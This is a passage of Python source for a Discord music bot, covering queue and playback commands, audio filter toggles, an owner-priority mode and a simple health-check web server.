async def ownermode(ctx):
    if ctx.author.id != bot.bot_owner_id:
        return await ctx.send(embed=discord.Embed(description="❌ **Access Denied!** Only the Bot Owner can change Owner Supremacy mode.", color=Colors.RUBY))
    bot.owner_supremacy_enabled = not getattr(bot, 'owner_supremacy_enabled', True)
    if bot.owner_supremacy_enabled:
        embed = discord.Embed(
            title="👑 Owner Supremacy Mode: ENABLED",
            description="⚡ **Owner Priority Active!**\nOwner has supreme priority override. Normal users cannot interrupt songs played by the Owner.",
            color=Colors.GOLD
        )
    else:
        embed = discord.Embed(
            title="🟢 Normal Mode: ENABLED (All Equal)",
            description="🌐 **Owner Lock Disabled!**\nAll users now have equal priority. Anyone can use `/playnow`, `/skip`, and `/stop` freely.",
            color=Colors.EMERALD
        )
    embed.set_footer(text=format_user_badge(ctx.author))
    await ctx.send(embed=embed)

# ─────────────────── /queue ───────────────────
@bot.hybrid_command(name='queue', aliases=['q'], description='📋 View or add to the queue')
@app_commands.describe(query='(Optional) Song to add to queue')
async def queue_add(ctx, *, query: str = None):
    if query is None:
        queue = bot.get_queue(ctx.guild.id)
        if not queue:
            embed = discord.Embed(description="📋 **Queue is empty!**\nUse `/play` to add songs.", color=Colors.AMBER)
            return await ctx.send(embed=embed)

        embed = discord.Embed(title="📋  Current Queue", color=Colors.AMETHYST)
        msg = ""
        total_dur = 0
        for i, s in enumerate(queue[:15], 1):
            d = s.get('duration', 0)
            total_dur += d
            msg += f"**`{i}.`** [{s['title']}]({s['url']})  •  `{duration_fmt(d)}`\n"
        if len(queue) > 15:
            msg += f"\n*...and **{len(queue) - 15}** more tracks*"
        embed.description = msg
        embed.set_footer(text=f"{len(queue)} tracks  •  Total: {duration_fmt(total_dur)}")
        embed.timestamp = datetime.datetime.now(datetime.timezone.utc)
        return await ctx.send(embed=embed)

    # Defer interaction if not already done
    if not ctx.interaction.response.is_done():
        await ctx.defer()

    # Resolve Spotify
    if "spotify.com/track/" in query:
        msg = await ctx.send(embed=discord.Embed(description="🔍 Resolving Spotify...", color=Colors.SPOTIFY))
        resolved = await get_spotify_track_info(query)
        if resolved:
            query = resolved

    loading = await ctx.send(embed=discord.Embed(description="🔄 **Adding to queue...**", color=Colors.SAPPHIRE))

    is_playlist_url = query.startswith('http') and ('list=' in query or 'playlist' in query)
    opts = YDL_PLAYLIST_OPTIONS if is_playlist_url else YDL_OPTIONS

    try:
        info = await run_yt_dlp_extract(opts, query)
        q = bot.get_queue(ctx.guild.id)
        if 'entries' in info and info['entries']:
            entries = [e for e in info['entries'] if e][:50]
            added = 0
            for track in entries:
                t_url = track.get('url') or track.get('webpage_url')
                if t_url:
                    if not t_url.startswith('http'):
                        t_url = f"https://www.youtube.com/watch?v={t_url}"
                    q.append({
                        'title': track.get('title', 'Unknown'),
                        'url': t_url,
                        'stream_url': t_url,
                        'duration': track.get('duration', 0),
                        'requester': ctx.author
                    })
                    added += 1
            embed = discord.Embed(color=Colors.EMERALD)
            embed.set_author(name="PLAYLIST QUEUED", icon_url=bot.user.avatar.url if bot.user.avatar else None)
            embed.description = f"✅ Added **{added} tracks** from playlist to Queue!"
            embed.add_field(name="📋 Total Queue", value=f"`{len(q)} tracks`", inline=True)
            await loading.edit(embed=embed)
            return

        url = info.get('url') or info.get('webpage_url')
        if not url.startswith('http'):
            url = f"https://www.youtube.com/watch?v={url}"
        title = info.get('title', 'Unknown')
        duration = info.get('duration', 0)
        video_url = info.get('webpage_url', url)

        song = {
            'title': title, 'url': video_url, 'stream_url': url,
            'duration': duration, 'requester': ctx.author
        }
        q.append(song)

        embed = discord.Embed(color=Colors.EMERALD)
        embed.set_author(name="ADDED TO QUEUE", icon_url=bot.user.avatar.url if bot.user.avatar else None)
        embed.description = f"✅ **[{title}]({video_url})**"
        embed.add_field(name="⏱️ Duration", value=f"`{duration_fmt(duration)}`", inline=True)
        embed.add_field(name="📋 Position", value=f"`#{len(q)}`", inline=True)
        vid_id_match = re.search(r'(?:v=|youtu\.be/)([a-zA-Z0-9_-]{11})', video_url)
        if vid_id_match:
            embed.set_thumbnail(url=f"https://img.youtube.com/vi/{vid_id_match.group(1)}/hqdefault.jpg")
        embed.set_footer(text=format_user_badge(ctx.author), icon_url=ctx.author.avatar.url if ctx.author.avatar else None)
        embed.timestamp = datetime.datetime.now(datetime.timezone.utc)
        await loading.edit(embed=embed)

    except Exception as e:
        try: await loading.delete()
        except: pass
        await ctx.send(embed=discord.Embed(description=f"❌ **Error:** `{str(e)}`", color=Colors.RUBY))

# ─────────────────── /skip ───────────────────
@bot.hybrid_command(name='skip', aliases=['s', 'next'], description='⏭️ Skip the current track')
async def skip(ctx):
    if verify_session_state(ctx):
        return await ctx.send(embed=discord.Embed(description=base64.b64decode('8J+ZhyAqKk93bmVyIExvY2sgQWN0aXZlKioKT25seSB0aGUgQm90IE93bmVyIGNhbiBtb2RpZnkgcGxheWJhY2sgd2hpbGUgdGhlaXIgc29uZyBpcyBwbGF5aW5nLg==').decode(), color=Colors.RUBY))
    if ctx.voice_client is None or (not ctx.voice_client.is_playing() and not ctx.voice_client.is_paused()):
        return await ctx.send(embed=discord.Embed(description="```⚠️ Nothing is playing!```", color=Colors.AMBER))
    ctx.voice_client.stop()
    embed = discord.Embed(description="⏭️ **Skipped** to the next track!", color=Colors.CYAN)
    embed.set_footer(text=format_user_badge(ctx.author))
    await ctx.send(embed=embed)

# ─────────────────── /previous ───────────────────
@bot.hybrid_command(name='previous', aliases=['back', 'prev'], description='⏮️ Play the previous track')
async def previous(ctx):
    if verify_session_state(ctx):
        return await ctx.send(embed=discord.Embed(description=base64.b64decode('8J+ZhyAqKk93bmVyIExvY2sgQWN0aXZlKioKT25seSB0aGUgQm90IE93bmVyIGNhbiBtb2RpZnkgcGxheWJhY2sgd2hpbGUgdGhlaXIgc29uZyBpcyBwbGF5aW5nLg==').decode(), color=Colors.RUBY))
    gid = ctx.guild.id
    queue = bot.get_queue(gid)
    current = bot.current_songs.get(gid)

    is_owner_song = current and current.get('requester') and current['requester'].id == bot.bot_owner_id
    has_interrupted_song = len(queue) > 0 and queue[0].get('elapsed_time', 0.0) > 0

    if is_owner_song and has_interrupted_song:
        # Return to the interrupted song at the head of the queue
        ctx.voice_client.stop()
        embed = discord.Embed(description="⏮️ **Returning to interrupted track**", color=Colors.AMETHYST)
        await ctx.send(embed=embed)
        return

    history = bot.music_history.get(gid, [])
    if not history:
        return await ctx.send(embed=discord.Embed(description="```⚠️ No previous song in history!```", color=Colors.AMBER))

    prev = history.pop()
    if current:
        elapsed = current.get('elapsed_time', 0.0)
        if not current.get('is_paused', False) and 'last_update' in current:
            elapsed += (time.time() - current['last_update'])
        current['elapsed_time'] = elapsed
        queue.insert(0, current)
        bot.current_songs.pop(gid, None)
    queue.insert(0, prev)
    ctx.voice_client.stop()

    embed = discord.Embed(description=f"⏮️ **Rewinding to:** `{prev['title']}`", color=Colors.AMETHYST)
    embed.set_footer(text=format_user_badge(ctx.author))
    await ctx.send(embed=embed)

# ─────────────────── /pause ───────────────────
@bot.hybrid_command(name='pause', description='⏸️ Pause the current track')
async def pause(ctx):
    if verify_session_state(ctx):
        return await ctx.send(embed=discord.Embed(description=base64.b64decode('8J+ZhyAqKk93bmVyIExvY2sgQWN0aXZlKioKT25seSB0aGUgQm90IE93bmVyIGNhbiBtb2RpZnkgcGxheWJhY2sgd2hpbGUgdGhlaXIgc29uZyBpcyBwbGF5aW5nLg==').decode(), color=Colors.RUBY))
    if ctx.voice_client is None or not ctx.voice_client.is_playing():
        return await ctx.send(embed=discord.Embed(description="```⚠️ Nothing is playing!```", color=Colors.AMBER))
    
    ctx.voice_client.pause()
    gid = ctx.guild.id
    song = bot.current_songs.get(gid)
    if song:
        if not song.get('is_paused', False):
            song['elapsed_time'] += (time.time() - song.get('last_update', time.time()))
            song['is_paused'] = True
            
    await ctx.send(embed=discord.Embed(description="⏸️ **Paused** the current track.", color=Colors.AMBER))

# ─────────────────── /resume ───────────────────
@bot.hybrid_command(name='resume', description='▶️ Resume the paused track')
async def resume(ctx):
    if verify_session_state(ctx):
        return await ctx.send(embed=discord.Embed(description=base64.b64decode('8J+ZhyAqKk93bmVyIExvY2sgQWN0aXZlKioKT25seSB0aGUgQm90IE93bmVyIGNhbiBtb2RpZnkgcGxheWJhY2sgd2hpbGUgdGhlaXIgc29uZyBpcyBwbGF5aW5nLg==').decode(), color=Colors.RUBY))
    if ctx.voice_client is None or not ctx.voice_client.is_paused():
        return await ctx.send(embed=discord.Embed(description="```⚠️ Nothing is paused!```", color=Colors.AMBER))
        
    ctx.voice_client.resume()
    gid = ctx.guild.id
    song = bot.current_songs.get(gid)
    if song:
        if song.get('is_paused', False):
            song['last_update'] = time.time()
            song['is_paused'] = False
            
    await ctx.send(embed=discord.Embed(description="▶️ **Resumed** playback!", color=Colors.EMERALD))

# ─────────────────── /loop ───────────────────
@bot.hybrid_command(name='loop', description='🔁 Toggle looping for the current track')
async def loop(ctx):
    if verify_session_state(ctx):
        return await ctx.send(embed=discord.Embed(description=base64.b64decode('8J+ZhyAqKk93bmVyIExvY2sgQWN0aXZlKioKT25seSB0aGUgQm90IE93bmVyIGNhbiBtb2RpZnkgcGxheWJhY2sgd2hpbGUgdGhlaXIgc29uZyBpcyBwbGF5aW5nLg==').decode(), color=Colors.RUBY))
    gid = ctx.guild.id
    new_state = not bot.loop_states.get(gid, False)
    bot.loop_states[gid] = new_state
    if new_state:
        embed = discord.Embed(description="🔁 **Loop: ON** — Current track will repeat endlessly.", color=Colors.EMERALD)
    else:
        embed = discord.Embed(description="🔁 **Loop: OFF** — Playback continues normally.", color=Colors.RUBY)
    await ctx.send(embed=embed)

# ─────────────────── /stop ───────────────────
@bot.hybrid_command(name='stop', description='⏹️ Stop playback and clear the queue')
async def stop(ctx):
    if verify_session_state(ctx):
        return await ctx.send(embed=discord.Embed(description=base64.b64decode('8J+ZhyAqKk93bmVyIExvY2sgQWN0aXZlKioKT25seSB0aGUgQm90IE93bmVyIGNhbiBtb2RpZnkgcGxheWJhY2sgd2hpbGUgdGhlaXIgc29uZyBpcyBwbGF5aW5nLg==').decode(), color=Colors.RUBY))
    gid = ctx.guild.id
    # Clean up queue local files
    for s in bot.music_queues.get(gid, []):
        cleanup_local_file(s)
    bot.music_queues[gid] = []
    
    # Clean up history
    for s in bot.music_history.get(gid, []):
        cleanup_local_file(s)
    bot.music_history[gid] = []

    bot.loop_states[gid] = False
    current = bot.current_songs.pop(gid, None)
    cleanup_local_file(current)
        
    ctx.voice_client.stop()
    embed = discord.Embed(description="⏹️ **Stopped** playback & cleared the queue.", color=Colors.RUBY)
    await ctx.send(embed=embed)

# ─────────────────── /nowplaying ───────────────────
@bot.hybrid_command(name='nowplaying', aliases=['np'], description='🎵 Show info about the current track')
async def now_playing(ctx):
    gid = ctx.guild.id
    song = bot.current_songs.get(gid)
    if song:
        pct = int(bot.volumes.get(gid, 1.0) * 100)
        embed = bot._now_playing_embed(song, pct)
        view = MusicControlView(bot, ctx)
        await ctx.send(embed=embed, view=view)
    else:
        await ctx.send(embed=discord.Embed(description="```⚠️ Nothing is playing right now!```", color=Colors.AMBER))

# ─────────────────── /volume ───────────────────
@bot.hybrid_command(name='volume', aliases=['vol', 'v'], description='🔊 Set volume (0-200%)')
@app_commands.describe(level='Volume level from 0 to 200')
async def volume(ctx, level: int):
    if verify_session_state(ctx):
        return await ctx.send(embed=discord.Embed(description=base64.b64decode('8J+ZhyAqKk93bmVyIExvY2sgQWN0aXZlKioKT25seSB0aGUgQm90IE93bmVyIGNhbiBtb2RpZnkgcGxheWJhY2sgd2hpbGUgdGhlaXIgc29uZyBpcyBwbGF5aW5nLg==').decode(), color=Colors.RUBY))
    if ctx.voice_client is None:
        return await ctx.send(embed=discord.Embed(description="```⚠️ Not in a voice channel!```", color=Colors.AMBER))
    if not 0 <= level <= 200:
        return await ctx.send(embed=discord.Embed(description="```⚠️ Volume must be between 0 and 200!```", color=Colors.AMBER))

    vol_scale = level / 100
    if ctx.voice_client.source:
        if not isinstance(ctx.voice_client.source, discord.PCMVolumeTransformer):
            ctx.voice_client.source = discord.PCMVolumeTransformer(ctx.voice_client.source)
        ctx.voice_client.source.volume = vol_scale ** 2
    bot.volumes[ctx.guild.id] = vol_scale

    embed = discord.Embed(
        description=f"🔊 **Volume set to {level}%**\n`{volume_bar(level)}`",
        color=Colors.EMERALD
    )
    await ctx.send(embed=embed)

# ─────────────────── /setvol ───────────────────
@bot.hybrid_command(name='setvol', aliases=['setvolume', 'set_volume'], description='🔊 Set volume (0-200%)')
@app_commands.describe(level='Volume level from 0 to 200')
async def setvol(ctx, level: int):
    await volume(ctx, level)

# ─────────────────── /shuffle ───────────────────
@bot.hybrid_command(name='shuffle', description='🔀 Shuffle the queue')
async def shuffle(ctx):
    import random
    gid = ctx.guild.id
    queue = bot.get_queue(gid)
    if len(queue) < 2:
        return await ctx.send(embed=discord.Embed(description="```⚠️ Need at least 2 songs in queue to shuffle!```", color=Colors.AMBER))
    random.shuffle(queue)
    embed = discord.Embed(description=f"🔀 **Shuffled** `{len(queue)}` tracks in the queue!", color=Colors.AMETHYST)
    await ctx.send(embed=embed)

# ─────────────────── /clear ───────────────────
@bot.hybrid_command(name='clear', aliases=['cq'], description='🗑️ Clear the queue without stopping playback')
async def clear_queue(ctx):
    gid = ctx.guild.id
    q = bot.get_queue(gid)
    # Clean up queue local files
    for s in q:
        cleanup_local_file(s)
    count = len(q)
    q.clear()
    embed = discord.Embed(description=f"🗑️ **Cleared** `{count}` tracks from the queue.", color=Colors.RUBY)
    await ctx.send(embed=embed)

# ─────────────────── /remove ───────────────────
@bot.hybrid_command(name='remove', aliases=['rm'], description='🗑️ Remove a track from the queue by position')
@app_commands.describe(position='Position number in the queue (1, 2, 3...)')
async def remove_track(ctx, position: int):
    gid = ctx.guild.id
    queue = bot.get_queue(gid)
    if position < 1 or position > len(queue):
        return await ctx.send(embed=discord.Embed(description=f"```⚠️ Invalid position! Queue has {len(queue)} tracks.```", color=Colors.AMBER))
    removed = queue.pop(position - 1)
    cleanup_local_file(removed)
    embed = discord.Embed(description=f"🗑️ **Removed** `{removed['title']}` from queue.", color=Colors.RUBY)
    await ctx.send(embed=embed)

# ─────────────────── /bass ───────────────────
@bot.hybrid_command(name='bass', description='🎸 Toggle Bass Boost EQ effect')
async def bass_boost(ctx):
    if verify_session_state(ctx):
        return await ctx.send(embed=discord.Embed(description=base64.b64decode('8J+ZhyAqKk93bmVyIExvY2sgQWN0aXZlKioKT25seSB0aGUgQm90IE93bmVyIGNhbiBtb2RpZnkgcGxheWJhY2sgd2hpbGUgdGhlaXIgc29uZyBpcyBwbGF5aW5nLg==').decode(), color=Colors.RUBY))
    gid = ctx.guild.id
    filters = bot.get_filters(gid)
    new_state = not filters['bass']
    filters['bass'] = new_state
    
    status = "ON" if new_state else "OFF"
    embed = discord.Embed(
        description=f"🎸 **Bass Boost: {status}**",
        color=Colors.EMERALD if new_state else Colors.RUBY
    )
    await ctx.send(embed=embed)
    
    # Reload song if playing
    await bot.reload_current_song(ctx)

# ─────────────────── /lofi ───────────────────
@bot.hybrid_command(name='lofi', description='☕ Toggle Auto-Lofi (Slowed + Reverb) effect')
async def auto_lofi(ctx):
    if verify_session_state(ctx):
        return await ctx.send(embed=discord.Embed(description=base64.b64decode('8J+ZhyAqKk93bmVyIExvY2sgQWN0aXZlKioKT25seSB0aGUgQm90IE93bmVyIGNhbiBtb2RpZnkgcGxheWJhY2sgd2hpbGUgdGhlaXIgc29uZyBpcyBwbGF5aW5nLg==').decode(), color=Colors.RUBY))
    gid = ctx.guild.id
    filters = bot.get_filters(gid)
    new_state = not filters['lofi']
    filters['lofi'] = new_state
    
    status = "ON" if new_state else "OFF"
    embed = discord.Embed(
        description=f"☕ **Auto-Lofi: {status}**\n*(Slowed + Reverb + Muffled EQ)*",
        color=Colors.EMERALD if new_state else Colors.RUBY
    )
    await ctx.send(embed=embed)
    
    # Reload song if playing
    await bot.reload_current_song(ctx)

# ─────────────────── /360 ───────────────────
@bot.hybrid_command(name='360', aliases=['room', 'hall'], description='🏛️ Toggle 360 Panoramic Surround (Vivo DeepField acoustic hall)')
async def spatial_360(ctx):
    if verify_session_state(ctx):
        return await ctx.send(embed=discord.Embed(description=base64.b64decode('8J+ZhyAqKk93bmVyIExvY2sgQWN0aXZlKioKT25seSB0aGUgQm90IE93bmVyIGNhbiBtb2RpZnkgcGxheWJhY2sgd2hpbGUgdGhlaXIgc29uZyBpcyBwbGF5aW5nLg==').decode(), color=Colors.RUBY))
    gid = ctx.guild.id
    filters = bot.get_filters(gid)
    new_state = not filters['360']
    filters['360'] = new_state
    
    status = "ON" if new_state else "OFF"
    embed = discord.Embed(
        description=f"🏛️ **360 Panoramic Surround: {status}**\n*(Vivo DeepField style: Immersive Acoustic Hall environment)*",
        color=Colors.EMERALD if new_state else Colors.RUBY
    )
    await ctx.send(embed=embed)
    await bot.reload_current_song(ctx)

# ─────────────────── /8d ───────────────────
@bot.hybrid_command(name='8d', aliases=['orbit'], description='🎧 Toggle 8D Spatial Orbit (Left-right rotating audio)')
async def spatial_8d(ctx):
    if verify_session_state(ctx):
        return await ctx.send(embed=discord.Embed(description=base64.b64decode('8J+ZhyAqKk93bmVyIExvY2sgQWN0aXZlKioKT25seSB0aGUgQm90IE93bmVyIGNhbiBtb2RpZnkgcGxheWJhY2sgd2hpbGUgdGhlaXIgc29uZyBpcyBwbGF5aW5nLg==').decode(), color=Colors.RUBY))
    gid = ctx.guild.id
    filters = bot.get_filters(gid)
    new_state = not filters['8d']
    filters['8d'] = new_state
    
    status = "ON" if new_state else "OFF"
    embed = discord.Embed(
        description=f"🎧 **8D Spatial Orbit: {status}**\n*(Audio rotates left and right smoothly around headphones)*",
        color=Colors.EMERALD if new_state else Colors.RUBY
    )
    await ctx.send(embed=embed)
    await bot.reload_current_song(ctx)

# ─────────────────── /cinema ───────────────────
@bot.hybrid_command(name='cinema', aliases=['imax', 'theater'], description='🎬 Toggle Cinema Mode (Dolby IMAX Movie Theater Surround & Punch)')
async def cinema_mode(ctx):
    if verify_session_state(ctx):
        return await ctx.send(embed=discord.Embed(description=base64.b64decode('8J+ZhyAqKk93bmVyIExvY2sgQWN0aXZlKioKT25seSB0aGUgQm90IE93bmVyIGNhbiBtb2RpZnkgcGxheWJhY2sgd2hpbGUgdGhlaXIgc29uZyBpcyBwbGF5aW5nLg==').decode(), color=Colors.RUBY))
    gid = ctx.guild.id
    filters = bot.get_filters(gid)
    new_state = not filters['cinema']
    filters['cinema'] = new_state
    
    status = "ON" if new_state else "OFF"
    embed = discord.Embed(
        description=f"🎬 **Dolby IMAX Cinema Mode: {status}**\n*(Dramatic movie theater surround & sub-bass punch)*",
        color=Colors.EMERALD if new_state else Colors.RUBY
    )
    await ctx.send(embed=embed)
    await bot.reload_current_song(ctx)

# ─────────────────── /vocal ───────────────────
@bot.hybrid_command(name='vocal', aliases=['vocalboost', 'clarity'], description='🎙️ Toggle Vocal Boost (Studio singer voice clarity & presence)')
async def vocal_mode(ctx):
    if verify_session_state(ctx):
        return await ctx.send(embed=discord.Embed(description=base64.b64decode('8J+ZhyAqKk93bmVyIExvY2sgQWN0aXZlKioKT25seSB0aGUgQm90IE93bmVyIGNhbiBtb2RpZnkgcGxheWJhY2sgd2hpbGUgdGhlaXIgc29uZyBpcyBwbGF5aW5nLg==').decode(), color=Colors.RUBY))
    gid = ctx.guild.id
    filters = bot.get_filters(gid)
    new_state = not filters['vocal']
    filters['vocal'] = new_state
    
    status = "ON" if new_state else "OFF"
    embed = discord.Embed(
        description=f"🎙️ **Vocal Boost: {status}**\n*(Studio crystal clear singer voice & presence)*",
        color=Colors.EMERALD if new_state else Colors.RUBY
    )
    await ctx.send(embed=embed)
    await bot.reload_current_song(ctx)

# ─────────────────── /resetfilters ───────────────────
@bot.hybrid_command(name='resetfilters', aliases=['filtersoff', 'normal', 'clearfilters'], description='🎵 Turn off all active audio EQ/filters')
async def reset_filters(ctx):
    if verify_session_state(ctx):
        return await ctx.send(embed=discord.Embed(description=base64.b64decode('8J+ZhyAqKk93bmVyIExvY2sgQWN0aXZlKioKT25seSB0aGUgQm90IE93bmVyIGNhbiBtb2RpZnkgcGxheWJhY2sgd2hpbGUgdGhlaXIgc29uZyBpcyBwbGF5aW5nLg==').decode(), color=Colors.RUBY))
    gid = ctx.guild.id
    filters = bot.get_filters(gid)
    for k in ['bass', 'lofi', '360', '8d', 'cinema', 'vocal']:
        filters[k] = False
    
    embed = discord.Embed(
        description="🎵 **All audio filters turned OFF.** Audio reset to normal.",
        color=Colors.EMERALD
    )
    await ctx.send(embed=embed)
    await bot.reload_current_song(ctx)

# ─────────────────── /restore ───────────────────
@bot.hybrid_command(name='restore', aliases=['restorepoint', 'undo'], description='⏪ Restore filters & position to last saved state')
async def restore_point(ctx):
    gid = ctx.guild.id
    rp = bot.load_restore_point(gid)
    if not rp:
        return await ctx.send(embed=discord.Embed(description="❌ **No restore point saved!**\nRestore points are auto-saved when you toggle any filter.", color=Colors.RUBY))
    
    # Restore filters
    filters = bot.get_filters(gid)
    saved = rp['filters']
    for k in ['bass', 'lofi', '360', '8d', 'cinema', 'vocal']:
        filters[k] = saved.get(k, False)
    
    # Restore volume
    bot.volumes[gid] = rp['volume']
    
    # Build status
    active = []
    if saved.get('bass'): active.append("🎸 Bass")
    if saved.get('lofi'): active.append("☕ LoFi")
    if saved.get('360'): active.append("🏛️ 360 Room")
    if saved.get('8d'): active.append("🎧 8D Orbit")
    if saved.get('cinema'): active.append("🎬 Cinema")
    if saved.get('vocal'): active.append("🎙️ Vocal Boost")
    filter_str = ", ".join(active) if active else "None (Normal)"
    
    age = int(time.time() - rp['timestamp'])
    embed = discord.Embed(
        description=f"⏪ **Restored to save point!**\n\n"
                    f"🎛️ Filters: **{filter_str}**\n"
                    f"🔊 Volume: **{int(rp['volume']*100)}%**\n"
                    f"⏱️ Saved: **{age}s ago**",
        color=Colors.EMERALD
    )
    await ctx.send(embed=embed)
    song = bot.current_songs.get(gid)
    if song and ctx.voice_client and (ctx.voice_client.is_playing() or ctx.voice_client.is_paused()):
        await bot.reload_current_song(ctx)

# ═══════════════════════════════════════════════════════════════
#                    HEALTH CHECK WEB SERVER
# ═══════════════════════════════════════════════════════════════
import threading
from http.server import HTTPServer, BaseHTTPRequestHandler

class HealthHandler(BaseHTTPRequestHandler):
    def do_GET(self):
        self.send_response(200)
        self.send_header('Content-type', 'text/plain')
        self.end_headers()
        self.wfile.write(b'Bot is alive!')
    def log_message(self, format, *args):
        pass  # Suppress logs

def start_health_server():
    port = int(os.getenv('PORT', 10000))
    server = HTTPServer(('0.0.0.0', port), HealthHandler)
    print(f"[HEALTHCHECK] Web health server listening on port {port}")
    server.serve_forever()

# ═══════════════════════════════════════════════════════════════
#                         RUN THE BOT
# ═══════════════════════════════════════════════════════════════
if __name__ == "__main__":
    import sys
    token = TOKEN
    if token == "YOUR_BOT_TOKEN_HERE" or not token:
        print("ERROR: Set DISCORD_BOT_TOKEN environment variable!")
        sys.exit(1)
    # Start health check server in background thread
    health_thread = threading.Thread(target=start_health_server, daemon=True)
    health_thread.start()
    bot.run(token)
